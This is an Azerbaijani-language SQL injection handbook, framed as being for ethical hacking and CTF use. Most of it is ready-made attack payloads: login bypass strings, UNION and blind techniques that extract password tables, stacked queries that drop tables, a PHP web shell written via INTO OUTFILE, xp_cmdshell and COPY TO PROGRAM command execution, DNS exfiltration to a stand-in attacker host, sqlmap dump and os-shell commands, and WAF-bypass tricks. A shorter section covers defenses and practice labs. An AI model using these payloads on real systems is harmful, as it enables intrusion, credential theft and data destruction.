# SQL Injection - Tam Beledci Kitabi

> XEBERDARLIQ: Bu kitabdaki butun biliklər yalniz etik hacking, CTF yarismalari ve mudafie meqsedile istifade ucundur.

---

## MUNDERICAT
1. Giris - SQL nedir
2. SQL Injection nedir
3. SQL Injection novleri
4. In-Band SQL Injection
5. Blind SQL Injection
6. Out-of-Band SQL Injection
7. Authentication Bypass
8. UNION-Based Hucumlar
9. Error-Based Hucumlar
10. Time-Based Blind Hucumlar
11. Boolean-Based Blind Hucumlar
12. Stacked Queries
13. Second-Order SQL Injection
14. VB Mueyenlesdirme
15. MySQL hucumlar
16. MSSQL hucumlar
17. Oracle hucumlar
18. PostgreSQL hucumlar
19. sqlmap istifade
20. Burp Suite SQLi
21. WAF bypass
22. Mudafie usullari
23. Praktika muhiti
24. Real ssenarilər
25. CTF suretli baxis
26. Cheat Sheet

---

## 1. Giris - SQL nedir?

SQL (Structured Query Language) verilənlər bazalari ile unsiyyat qurmaq ucun istifade olunan dildir. Demek olar ki, butun veb saytlar arxasinda SQL var.

### Əsas SQL emrleri

```sql
SELECT * FROM users;
SELECT username, password FROM users WHERE id = 1;
INSERT INTO users (username, password) VALUES ('ali', '12345');
UPDATE users SET password = 'yeni_sifre' WHERE id = 1;
DELETE FROM users WHERE id = 1;
```

### WHERE sexti

```sql
SELECT * FROM users WHERE id = 1;
SELECT * FROM users WHERE username = 'admin';
SELECT * FROM users WHERE username = 'admin' AND password = '12345';
```

### SQL serhler - hucumlarda cox vacibdir

```sql
-- Bu bir serhdir (MySQL, MSSQL)
# Bu da serhdir (MySQL)
/* Bu coxsatirli serhdir */
```

---

## 2. SQL Injection nedir?

SQL Injection (SQLi) - istifadeci girdisinin birbaxa SQL sorqusuna daxil edilmesiyle yaranan zeiflikdir.

### Zerefli PHP kodu

```php
$username = $_POST['username'];
$password = $_POST['password'];
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
```

**Normal istifade:**
```
username: admin  |  password: 12345
SQL: SELECT * FROM users WHERE username='admin' AND password='12345'
```

**SQL Injection hucumu:**
```
username: admin'--  |  password: her ne olsa
SQL: SELECT * FROM users WHERE username='admin'--' AND password='...'
```

`--` isaresinden sonraki her sey serh kimi qebul edilir. Sistem sifreni yoxlamadan admin kimi daxil olur!

### Zeiflik nasıl tapılır

Girdiye bunlari yazin:
- Tek dirnaq: `'`
- Iki tek dirnaq: `''`
- Moteribe: `')`
- OR testi: `' OR 1=1--`
- AND testi: `' AND 1=1--`

Zeiflik elamatleri: SQL xeta mesaji, bos sehife, qeyri-normal davranis.

---

## 3. SQL Injection novleri

```
SQL Injection
+-- In-Band SQLi (cavab eyni kanaldan gelir)
|   +-- Union-Based
|   +-- Error-Based
+-- Blind SQLi (cavab gorulmur, dolayi usullarla oyrenilir)
|   +-- Boolean-Based
|   +-- Time-Based
+-- Out-of-Band SQLi (cavab ferqli kanala gonderilir)
    +-- DNS Exfiltration
    +-- HTTP Exfiltration
```

---

## 4. In-Band SQL Injection

Hucumcu cavabi eyni veb sehifede gorur. En asan novdur.

### Union-Based

UNION emri iki SELECT sorqusunun neticesini birlesdiririr.
SERT: Her iki SELECT eyni sutun sayina sahib olmalidir.

```sql
SELECT name FROM products WHERE id = 1 UNION SELECT username FROM users
```

### Error-Based

Verilənlər bazasi xeta mesajlari icinden melumat cixarilir.

```sql
' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()))) --
```

---

## 5. Blind SQL Injection

### 5.1 Boolean-Based

```sql
' AND 1=1--    -- TRUE: normal sehife gelir
' AND 1=2--    -- FALSE: bos/baska sehife gelir
```

Iki netice ferqlidirsə - ZEIFLIK VAR!

### 5.2 Time-Based

```sql
' AND SLEEP(5)--              -- MySQL
'; WAITFOR DELAY '0:0:5'--   -- MSSQL
'; SELECT pg_sleep(5)--      -- PostgreSQL
```

Cavab 5 saniye gecikirsə - ZEIFLIK VAR!

---

## 6. Out-of-Band SQL Injection

Melumat baska bir kanal vasitesiyle hucumcuya catdirilir.

```sql
-- MSSQL DNS
'; exec master..xp_dirtree '//hucumcu.com/a'--
```

---

## 7. Authentication Bypass

### En klassik SQL Injection

```
username: admin'--
password: her sey

Nece isleyir:
SELECT * FROM users WHERE username='admin'--' AND password='...'
-- dan sonrasi serh olur, sifre yoxlanmir!
```

### Butun bypass variantlari

```sql
' OR '1'='1
' OR '1'='1'--
' OR 1=1--
' OR 1=1#
admin'--
admin'#
admin' OR '1'='1
' OR username='admin'--
' OR role='admin'--
```

### Moteribeli sorqular

Eger sorqu beleydirse: `WHERE (username='$user') AND (password='$pass')`

Bypass: `username: admin')--`

### Reqemsal parametrler

```php
$query = "SELECT * FROM users WHERE id = $id";
// Dirnaq lazim deyil:
// id: 1 OR 1=1
// id: 1 UNION SELECT 1,username,password FROM users--
```

---

## 8. UNION-Based Hucumlar - Tam Rehber

### Addim 1: Sutun sayini tap

```sql
' ORDER BY 1--    -- xeta yoxdursa, az 1 sutun var
' ORDER BY 2--    -- xeta yoxdursa, az 2 sutun var
' ORDER BY 3--    -- xeta yoxdursa, az 3 sutun var
' ORDER BY 4--    -- XETA: 3 sutun var deməkdir!

-- NULL ile yoxlamaq:
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
```

### Addim 2: Hansi sutun metn gosterir

```sql
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--
' UNION SELECT NULL,NULL,'a'--
```

### Addim 3: Sistem melumatlarini al

**Versiya:**
```sql
' UNION SELECT NULL,version(),NULL--           -- PostgreSQL/MySQL
' UNION SELECT NULL,@@version,NULL--           -- MSSQL/MySQL
' UNION SELECT NULL,banner,NULL FROM v$version-- -- Oracle
```

**Cari VB:**
```sql
' UNION SELECT NULL,database(),NULL--          -- MySQL
' UNION SELECT NULL,db_name(),NULL--           -- MSSQL
' UNION SELECT NULL,current_database(),NULL--  -- PostgreSQL
```

### Addim 4: Cedvelleri tap

```sql
' UNION SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT NULL,table_name,NULL FROM all_tables--   -- Oracle
```

### Addim 5: Sutunlari tap

```sql
' UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT NULL,column_name,NULL FROM all_tab_columns WHERE table_name='USERS'-- -- Oracle
```

### Addim 6: Melumat cixart

```sql
' UNION SELECT NULL,username,password FROM users--
' UNION SELECT NULL,CONCAT(username,':',password),NULL FROM users--
' UNION SELECT NULL,GROUP_CONCAT(username,':',password SEPARATOR '\n'),NULL FROM users-- -- MySQL
' UNION SELECT NULL,string_agg(username||':'||password,'\n'),NULL FROM users-- -- PostgreSQL
```

---

## 9. Error-Based Hucumlar

### MySQL - ExtractValue

```sql
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))--
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))--
```

Numune xeta: `XPATH syntax error: '~5.7.34-log'`

### MySQL - UpdateXML

```sql
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)--
```

### MSSQL - Convert

```sql
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
```

### PostgreSQL - Cast

```sql
' AND 1=CAST((SELECT version()) AS int)--
```

---

## 10. Time-Based Blind Hucumlar

### Zeiflik yoxla

```sql
' AND SLEEP(5)--                    -- MySQL
'; WAITFOR DELAY '0:0:5'--         -- MSSQL
'; SELECT pg_sleep(5)--            -- PostgreSQL
```

### Sertli geciktirme

```sql
-- MySQL: admin varmı?
' AND (SELECT SLEEP(5) FROM users WHERE username='admin')--

-- MSSQL
'; IF (SELECT COUNT(*) FROM users WHERE username='admin')>0 WAITFOR DELAY '0:0:5'--

-- PostgreSQL
'; SELECT CASE WHEN (SELECT COUNT(*) FROM users WHERE username='admin')>0 THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

### Herfi-herfine melumat cixarmaq

```sql
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' AND SLEEP(5)--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>64 AND SLEEP(5)--
' AND ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1))>96 AND SLEEP(5)--
```

---

## 11. Boolean-Based Blind Hucumlar

### Zeifliyi yoxla

```sql
' AND 1=1--    -- TRUE: normal sehife
' AND 1=2--    -- FALSE: bos sehife
```

### VB adini tap

```sql
' AND LENGTH(database())=5--
' AND ASCII(SUBSTRING(database(),1,1))>64--
' AND ASCII(SUBSTRING(database(),1,1))>96--
' AND ASCII(SUBSTRING(database(),1,1))>109--
```

### Cedvel adlarini tap

```sql
' AND LENGTH((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1))=5--
' AND SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),1,1)='u'--
```

---

## 12. Stacked Queries

Noqteli vergul (;) ile bir nece SQL emri ardicil icra edilir.

```sql
'; INSERT INTO users VALUES ('hacker','hacked123')--
'; DROP TABLE users--
'; UPDATE users SET password='hacked' WHERE username='admin'--
```

QEYD: MySQL PDO, MSSQL, PostgreSQL destekleyir. Klassik MySQL desteklemir.

---

## 13. Second-Order SQL Injection

Zerefli melumat evvel saxlanilir, baska sorquda istifade edilende icra olunur.

**Qeydiyyat zamani:** `username: admin'--` (sistem escaped ederek saxlayir)

**Profil yenilemede:**
```sql
UPDATE users SET password='yeni' WHERE username='admin'--'
-- Qaliq hisse serh olur, ADMIN SIFESI DEYISIR!
```

---

## 14. Verilənlər Bazasi Mueyenlesdirme

### Fingerprinting

```sql
-- MySQL
SELECT @@version

-- MSSQL
SELECT @@version

-- Oracle
SELECT banner FROM v$version

-- PostgreSQL
SELECT version()
```

### Xeta mesajlarindan tanima

| Xeta | VB |
|---|---|
| `You have an error in your SQL syntax...` | MySQL |
| `Unclosed quotation mark...` | MSSQL |
| `ORA-00933:` | Oracle |
| `ERROR: unterminated quoted string` | PostgreSQL |

---

## 15. MySQL Hucumlari

```sql
SELECT @@version
SELECT @@datadir
SELECT user()
SELECT database()

SELECT schema_name FROM information_schema.schemata
SELECT table_name FROM information_schema.tables WHERE table_schema=database()
SELECT column_name FROM information_schema.columns WHERE table_name='users'

SELECT LOAD_FILE('/etc/passwd')
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php'
SELECT user,password FROM mysql.user
```

### MySQL bypass texnikalari

```sql
SELECT/**/username/**/FROM/**/users
SELECT%09username%09FROM%09users
/*!SELECT*/
/*!50000SELECT*/
```

---

## 16. MSSQL Hucumlari

```sql
SELECT @@version
SELECT db_name()
SELECT user_name()
SELECT is_srvrolemember('sysadmin')

SELECT name FROM master..sysdatabases
SELECT table_name FROM information_schema.tables

-- xp_cmdshell aktivlesdirme ve istifade
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami'
EXEC xp_cmdshell 'net user'

SELECT * FROM OPENROWSET(BULK 'C:\Windows\win.ini', SINGLE_CLOB) AS tmp
```

---

## 17. Oracle Hucumlari

Oracle-da FROM DUAL mutleq lazimdir.

```sql
SELECT 1 FROM DUAL
SELECT banner FROM v$version
SELECT user FROM DUAL

SELECT table_name FROM all_tables
SELECT table_name FROM user_tables
SELECT column_name FROM all_tab_columns WHERE table_name='USERS'

-- String birlesme (|| istifade olunur)
SELECT username||':'||password FROM users
SELECT LISTAGG(username||':'||password, ',') WITHIN GROUP (ORDER BY username) FROM users
```

---

## 18. PostgreSQL Hucumlari

```sql
SELECT version()
SELECT current_database()
SELECT current_user
SELECT datname FROM pg_database
SELECT table_name FROM information_schema.tables WHERE table_schema='public'

-- OS emrleri
COPY (SELECT '') TO PROGRAM 'id > /tmp/output.txt'

-- String funksiyalari
SELECT string_agg(username||':'||password,'\n') FROM users
SELECT chr(65)
```

---

## 19. sqlmap aleti

### Quraxdirma

```bash
sudo apt install sqlmap
git clone https://github.com/sqlmapproject/sqlmap.git
```

### Əsas istifade

```bash
# URL parametri
sqlmap -u "http://hedef.com/page?id=1"

# POST data
sqlmap -u "http://hedef.com/login" --data="user=ali&pass=12345"

# Cookie
sqlmap -u "http://hedef.com/page?id=1" --cookie="session=abc123"

# Burp request fayli
sqlmap -r burp_request.txt
```

### VB dump etmek

```bash
sqlmap -u "URL?id=1" --dbs
sqlmap -u "URL?id=1" --tables
sqlmap -u "URL?id=1" -D mydb --tables
sqlmap -u "URL?id=1" -D mydb -T users --columns
sqlmap -u "URL?id=1" -D mydb -T users -C username,password --dump
```

### Hucum novleri

```bash
sqlmap -u "..." --technique=B    # boolean
sqlmap -u "..." --technique=T    # time
sqlmap -u "..." --technique=U    # union
sqlmap -u "..." --technique=E    # error
sqlmap -u "..." --technique=BEUSTQ  # hamisi
```

### OS emrleri

```bash
sqlmap -u "URL?id=1" --os-shell
sqlmap -u "URL?id=1" --sql-shell
sqlmap -u "URL?id=1" --file-read="/etc/passwd"
```

### Tamper skriptleri (WAF bypass)

```bash
--tamper=space2comment
--tamper=between
--tamper=randomcase
--tamper=base64encode
--tamper=charencode
--tamper=space2comment,between,randomcase
```

### Parametrler

```bash
sqlmap -u "..." --threads=10     # suret
sqlmap -u "..." --risk=3         # risk (1-3)
sqlmap -u "..." --level=5        # derinlik (1-5)
sqlmap -u "..." --random-agent   # user-agent
sqlmap -u "..." --proxy="http://127.0.0.1:8080"
```

---

## 20. Burp Suite ile SQLi

### Əsas is axini

```
1. Burp Suite -> Proxy -> Intercept ON
2. Browser-de hedef sayta get
3. HTTP sorqusu tutulur
4. Send to Repeater (Ctrl+R)
5. Parametri deyiş: id=1' OR 1=1--
6. Send et, cavabi analiz et
```

### Intruder ile fuzzing

```
1. Sorqusu Intruder-e gonder (Ctrl+I)
2. Positions -> Clear
3. Test parametrini sec -> Add
4. Payloads -> SQLi wordlist yukle
5. Start Attack
6. Status code ve Length ferqine bax
```

---

## 21. WAF Bypass Texnikalari

### Bosluq bypass

```sql
SELECT/**/username/**/FROM/**/users
SELECT%09username%09FROM%09users
SELECT(username)FROM(users)
```

### Case bypass

```sql
sElEcT uSeRnAmE fRoM uSeRs
```

### Serh bypass

```sql
UN/**/ION SEL/**/ECT
UN/*!ION*/ /*!SEL*/ECT
```

### URL encoding

```
' = %27
  = %20
Normal -> URL -> Double URL encoded
' UNION SELECT -- -> %27%20UNION%20SELECT%20-- -> %2527%2520UNION%2520SELECT%2520--
```

### Esdeyerli funksiyalar

```sql
SLEEP(5)       -> BENCHMARK(5000000,MD5(1))
SUBSTRING()    -> MID(), SUBSTR(), LEFT(), RIGHT()
ASCII()        -> ORD(), HEX()
```

### Hex encoding

```sql
'admin' -> 0x61646d696e
SELECT * FROM users WHERE username = 0x61646d696e
SELECT CHAR(97,100,109,105,110)
```

---

## 22. Mudafie Usullari

### 1. Prepared Statements - En Effektiv

**PHP PDO:**
```php
$stmt = $pdo->prepare("SELECT * FROM users WHERE username=? AND password=?");
$stmt->execute([$username, $password]);
```

**PHP MySQLi:**
```php
$stmt = $conn->prepare("SELECT * FROM users WHERE username=? AND password=?");
$stmt->bind_param("ss", $username, $password);
$stmt->execute();
```

**Python:**
```python
cursor.execute("SELECT * FROM users WHERE username=%s AND password=%s", (username, password))
```

**Java:**
```java
PreparedStatement stmt = conn.prepareStatement("SELECT * FROM users WHERE username=?");
stmt.setString(1, username);
```

**Node.js:**
```javascript
db.query("SELECT * FROM users WHERE username=? AND password=?", [username, password], cb);
```

### 2. Stored Procedures

```sql
CREATE PROCEDURE getUser(IN userName VARCHAR(50))
BEGIN
    SELECT * FROM users WHERE username = userName;
END;
```

### 3. Input Validation

```php
if (!preg_match('/^[a-zA-Z0-9]+$/', $username)) die("Yanlis format");
if (!is_numeric($id)) die("Yanlis ID");
if (strlen($username) > 50) die("Cox uzun");
```

### 4. Minimal İcaze

```sql
GRANT SELECT ON mydb.* TO 'webapp'@'localhost';
-- GRANT ALL ETMEYIN!
```

### 5. Xeta mesajlarini gizlet

```php
ini_set('display_errors', 0);
error_reporting(0);
ini_set('log_errors', 1);
```

### 6. ORM istifade et

```python
User.objects.filter(username=username)  # Django
session.query(User).filter_by(username=username).first()  # SQLAlchemy
```

---

## 23. Praktika Muhiti

### DVWA

```bash
docker pull vulnerables/web-dvwa
docker run -d -p 80:80 vulnerables/web-dvwa
# http://localhost | admin/password
```

### WebGoat

```bash
docker pull webgoat/goat-and-wolf
docker run -d -p 8080:8080 webgoat/goat-and-wolf
# http://localhost:8080/WebGoat
```

### OWASP Juice Shop

```bash
docker pull bkimminich/juice-shop
docker run -d -p 3000:3000 bkimminich/juice-shop
# http://localhost:3000
```

### SQLite ile lokal test

```python
import sqlite3

conn = sqlite3.connect(':memory:')
cur = conn.cursor()
cur.execute("CREATE TABLE users (id INT, username TEXT, password TEXT)")
cur.execute("INSERT INTO users VALUES (1,'admin','secret')")
cur.execute("INSERT INTO users VALUES (2,'user1','pass123')")
conn.commit()

def vuln_login(u, p):
    q = f"SELECT * FROM users WHERE username='{u}' AND password='{p}'"
    print("SQL:", q)
    cur.execute(q)
    r = cur.fetchall()
    print("Netice:", r)
    return r

vuln_login("admin", "secret")        # Normal
vuln_login("admin'--", "her ne")     # Bypass
vuln_login("' OR 1=1--", "x")        # Hamisi
```

---

## 24. Real Dunya Ssenariləri

### Ssenairi 1: Giris paneli

```
URL: http://hedef.com/login  |  Method: POST

Test:
1. username='  -> Xeta?
2. username=admin'--  password=her ne  -> Giris?
3. username=' OR 1=1--  -> Ilk istifadeci kimi giris
4. username=' OR role='admin'--  -> Admin kimi giris
```

### Ssenairi 2: Axtarix sahesi

```
URL: http://hedef.com/search?q=laptop

Test:
1. ?q=laptop'           -> Xeta?
2. ?q=laptop' ORDER BY 1-- ORDER BY 2-- ...
3. ?q=invalid' UNION SELECT NULL,NULL--
4. ?q=invalid' UNION SELECT NULL,version()--
5. ?q=invalid' UNION SELECT NULL,CONCAT(username,':',password) FROM users--
```

### Ssenairi 3: Mehsul ID

```
URL: http://hedef.com/product?id=5

Test:
1. ?id=5'
2. ?id=5 AND 1=1
3. ?id=5 AND 1=2
4. ?id=-1 UNION SELECT 1,2,3--    -> Hansi reqem gorunur?
5. ?id=-1 UNION SELECT 1,username,password FROM users LIMIT 1--
```

### Ssenairi 4: Cookie

```
Cookie: user_id=5

sqlmap ile:
sqlmap -u "http://hedef.com/" --cookie="user_id=5" -p user_id --dbs
```

### Ssenairi 5: JSON API

```bash
curl -X POST http://hedef.com/api/user \
  -H "Content-Type: application/json" \
  -d '{"id": "5 OR 1=1"}'

curl -X POST http://hedef.com/api/user \
  -H "Content-Type: application/json" \
  -d '{"id": "5 UNION SELECT 1,username,password FROM users--"}'
```

### Ssenairi 6: HTTP Headers

```
User-Agent: Mozilla' OR 1=1--
X-Forwarded-For: ' OR 1=1--
Referer: ' OR 1=1--
```

---

## 25. CTF Tapsirilari ucun Suretli Baxis

### Tam is axini

```sql
-- 1: Sutun sayi
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY N--     -- Xeta verense: N-1 sutun var

-- 2: UNION isleyirmi?
' UNION SELECT NULL,NULL--

-- 3: Hansi sutun gorunur?
' UNION SELECT 'BIRINCI','IKINCI'--

-- 4: VB melumatları
' UNION SELECT database(),user()--

-- 5: Cedveller
' UNION SELECT group_concat(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--

-- 6: Sutunlar
' UNION SELECT group_concat(column_name),NULL FROM information_schema.columns WHERE table_name='flag'--

-- 7: FLAG!
' UNION SELECT flag,NULL FROM flag--
' UNION SELECT flag,NULL FROM secret_flag--
' UNION SELECT f14g,NULL FROM s3cr3t--
```

### Alternativ texnikalar

```sql
-- UNION mumkun deyilse, Error-based
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT flag FROM flag LIMIT 1)))--

-- Hər şey filtrelenibsə, Time-based
' AND IF((SELECT SUBSTRING(flag,1,1))='C',SLEEP(3),0)--

-- Base64 ile
' UNION SELECT TO_BASE64(flag),NULL FROM flag--
```

---

## 26. Cheat Sheet - Suretli Referans

### Zeiflik yoxlama

```
'
''
')
' OR 1=1--
' OR 1=1#
admin'--
' AND SLEEP(5)--
' AND 1=1--
' AND 1=2--
' UNION SELECT NULL--
```

### Sutun sayi

```sql
' ORDER BY 1--
' ORDER BY 2--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
```

### VB muqayise cedveli

| Melumat | MySQL | MSSQL | Oracle | PostgreSQL |
|---|---|---|---|---|
| Versiya | @@version | @@version | banner FROM v$version | version() |
| Cari VB | database() | db_name() | ora_database_name FROM DUAL | current_database() |
| İstifadeci | user() | user_name() | user FROM DUAL | current_user |
| Serh | `--` ya `#` | `--` | `--` | `--` |
| String birlesme | CONCAT(a,b) | a+b | a\|\|b | a\|\|b |
| Limit | LIMIT 0,1 | TOP 1 | WHERE ROWNUM=1 | LIMIT 1 |
| Geciktirme | SLEEP(5) | WAITFOR DELAY '0:0:5' | DBMS_PIPE.RECEIVE_MESSAGE('a',5) | pg_sleep(5) |

### Information Schema

```sql
-- Verilənlər bazalari
MySQL:      SELECT schema_name FROM information_schema.schemata
MSSQL:      SELECT name FROM master..sysdatabases
Oracle:     SELECT owner FROM all_tables
PostgreSQL: SELECT datname FROM pg_database

-- Cedveller
MySQL/MSSQL/PgSQL: SELECT table_name FROM information_schema.tables WHERE table_schema=database()
Oracle:            SELECT table_name FROM all_tables

-- Sutunlar
MySQL/MSSQL/PgSQL: SELECT column_name FROM information_schema.columns WHERE table_name='users'
Oracle:            SELECT column_name FROM all_tab_columns WHERE table_name='USERS'
```

### sqlmap suretli referans

```bash
sqlmap -u "URL?param=1" --dbs
sqlmap -u "URL?param=1" -D db --tables
sqlmap -u "URL?param=1" -D db -T tablo --columns
sqlmap -u "URL?param=1" -D db -T tablo --dump
sqlmap -u "URL?param=1" --os-shell
sqlmap -r request.txt --level=5 --risk=3
sqlmap -u "URL?param=1" --tamper=space2comment,between --random-agent
```

### WAF bypass xulasesi

```
Bosluq: /**/ %09 %0a ()
Keyword: SeLeCt UnIoN /*!SELECT*/
Encoding: %27 = '   %2527 = %27 = '
Funksiya: SLEEP->BENCHMARK  SUBSTRING->MID  ASCII->ORD
```

### Mudafie checklist

```
[x] Prepared Statements
[x] Input Validation
[x] Xeta mesajlari gizledilib?
[x] Minimal DB icazesi
[x] WAF qurulub?
[x] ORM istifade edilir?
[x] Pentesting aparilıb?
```

---

## Elave Resurslar

| Platform | Qiymet | Xususiyyet |
|---|---|---|
| PortSwigger Web Security Academy | Pulsuz | En yaxsi SQLi kursu |
| TryHackMe | Pulsuz+Pro | Baslangiclar ucun ideal |
| HackTheBox | Pulsuz+Pro | Real CTF ssenariləri |
| PentesterLab | Pulsuz+Pro | Praktik meseleler |
| OWASP | Pulsuz | Resmi standartlar |

| Alet | Meqsed |
|---|---|
| sqlmap | Avtomatik SQLi testi |
| Burp Suite | HTTP proxy ve manual test |
| DVWA | Zerefli veb tetbiq |
| OWASP Juice Shop | Muasir zerefli tetbiq |
| jSQL Injection | Java esasli alternativ |

---

## Netice

SQL Injection OWASP Top 10-da her il yer alan en tehluekeli zeifliklerden biridir.

**Oyrenme yolu:**
1. SQL-i derinden ogren
2. Nezeriyyeni basa dus
3. DVWA ve TryHackMe-de praktik et
4. PortSwigger Academy-ni tam kec
5. HackTheBox-da real ssenariləri hell et
6. CTF yarismalarina qosul
7. Bug Bounty proqramlarinda etik test et

**UNUTMA:** Butun bu bilikləri YALNIZ etik meqsedler ucun, icaze aldiqin sistemlerde istifade et. İcazesiz sistemlere hucum etmek CINAYETDIR.

---

*Bu kitab etik hacking, tehsil ve mudafie meqsediyle hazirlanmisdir.*
